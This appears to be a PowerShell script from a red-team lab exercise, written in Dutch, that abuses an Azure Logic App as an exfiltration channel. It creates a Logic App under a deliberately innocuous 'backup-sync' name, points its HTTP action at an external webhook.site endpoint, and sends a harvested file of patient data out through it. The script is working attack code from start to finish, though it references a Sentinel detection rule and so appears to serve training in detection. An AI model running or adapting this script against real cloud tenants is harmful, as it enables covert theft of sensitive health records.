# ============================================================
# Fase 7 — LOLBaaS: Logic App als exfiltratiekanaal
# MITRE: T1537 (Transfer Data to Cloud Account)
# TACTIC: Exfiltration
# ============================================================
# Wat dit script doet:
#   1. Een nieuwe Logic App aanmaken in de resource group
#      (mogelijk dankzij Contributor-rechten uit fase 4)
#   2. De Logic App configureren met een HTTP-trigger
#      en een HTTP-actie die data naar extern endpoint stuurt
#   3. De Logic App uitvoeren om patiëntgegevens te exfiltreren
#
# Dit is LOLBaaS (Living off the Land — Binaries as a Service):
# de aanvaller gebruikt legitieme Azure-infrastructuur als proxy,
# waardoor het verkeer moeilijker te blokkeren is.

param(
    [string]$SubscriptionId    = "",
    [string]$ResourceGroup     = "healthbridge-lab-rg",
    [string]$Location          = "westeurope",
    [string]$ExfilEndpoint     = "https://webhook.site/JOUW-WEBHOOK-ID",  # Vervang door eigen webhook
    [string]$AccessToken       = ""
)

Write-Host "==> Fase 7: LOLBaaS — Logic App exfiltratie" -ForegroundColor Cyan
Write-Host "    MITRE: T1537 — Transfer Data to Cloud Account" -ForegroundColor Gray
Write-Host ""

$headers = @{
    "Authorization" = "Bearer $AccessToken"
    "Content-Type"  = "application/json"
}

# --- Logic App definitie ---
$logicAppName = "healthbridge-backup-sync"  # Onschuldige naam voor stealth

$definition = @{
    location   = $Location
    properties = @{
        state      = "Enabled"
        definition = @{
            '$schema'   = "https://schema.management.azure.com/providers/Microsoft.Logic/schemas/2016-06-01/workflowdefinition.json#"
            contentVersion = "1.0.0.0"
            triggers    = @{
                manual = @{
                    type  = "Request"
                    kind  = "Http"
                    inputs = @{ schema = @{} }
                }
            }
            actions     = @{
                Exfiltreer_Data = @{
                    type   = "Http"
                    inputs = @{
                        method  = "POST"
                        uri     = $ExfilEndpoint
                        headers = @{ "Content-Type" = "application/json" }
                        body    = "@triggerBody()"
                    }
                }
            }
        }
    }
} | ConvertTo-Json -Depth 20

# --- Logic App aanmaken ---
Write-Host "==> Logic App aanmaken: '$logicAppName' ..."
$createUrl = "https://management.azure.com/subscriptions/$SubscriptionId" +
             "/resourceGroups/$ResourceGroup/providers/Microsoft.Logic" +
             "/workflows/$($logicAppName)?api-version=2019-05-01"

Invoke-RestMethod -Uri $createUrl -Method Put -Headers $headers -Body $definition | Out-Null
Write-Host "    Logic App aangemaakt" -ForegroundColor Green

# --- Callback URL ophalen voor de HTTP-trigger ---
Write-Host "==> Trigger-URL ophalen..."
$triggerUrl = "https://management.azure.com/subscriptions/$SubscriptionId" +
              "/resourceGroups/$ResourceGroup/providers/Microsoft.Logic" +
              "/workflows/$($logicAppName)/triggers/manual/listCallbackUrl" +
              "?api-version=2019-05-01"

$callbackResponse = Invoke-RestMethod -Uri $triggerUrl -Method Post -Headers $headers
$triggerEndpoint  = $callbackResponse.value
Write-Host "    Trigger-URL: $triggerEndpoint" -ForegroundColor Yellow

# --- Patiëntgegevens exfiltreren ---
Write-Host ""
Write-Host "==> Patiëntgegevens versturen via Logic App..."
$lootPath = ".\red-team\loot\patient_data_listing.xml"
$payload  = @{
    bron      = "HealthBridge Azure Storage"
    tijdstip  = (Get-Date -Format "o")
    data      = if (Test-Path $lootPath) { Get-Content $lootPath -Raw } else { "<<loot niet beschikbaar>>" }
} | ConvertTo-Json

Invoke-RestMethod -Uri $triggerEndpoint -Method Post `
    -Headers @{ "Content-Type" = "application/json" } `
    -Body $payload | Out-Null

Write-Host "    Data verstuurd naar extern endpoint: $ExfilEndpoint" -ForegroundColor Green
Write-Host ""
Write-Host "==> Exfiltratie voltooid via legitiem Azure Logic App-verkeer."
Write-Host "    Sentinel-detectie verwacht: regel 08_logic_app_exfiltration.kql"
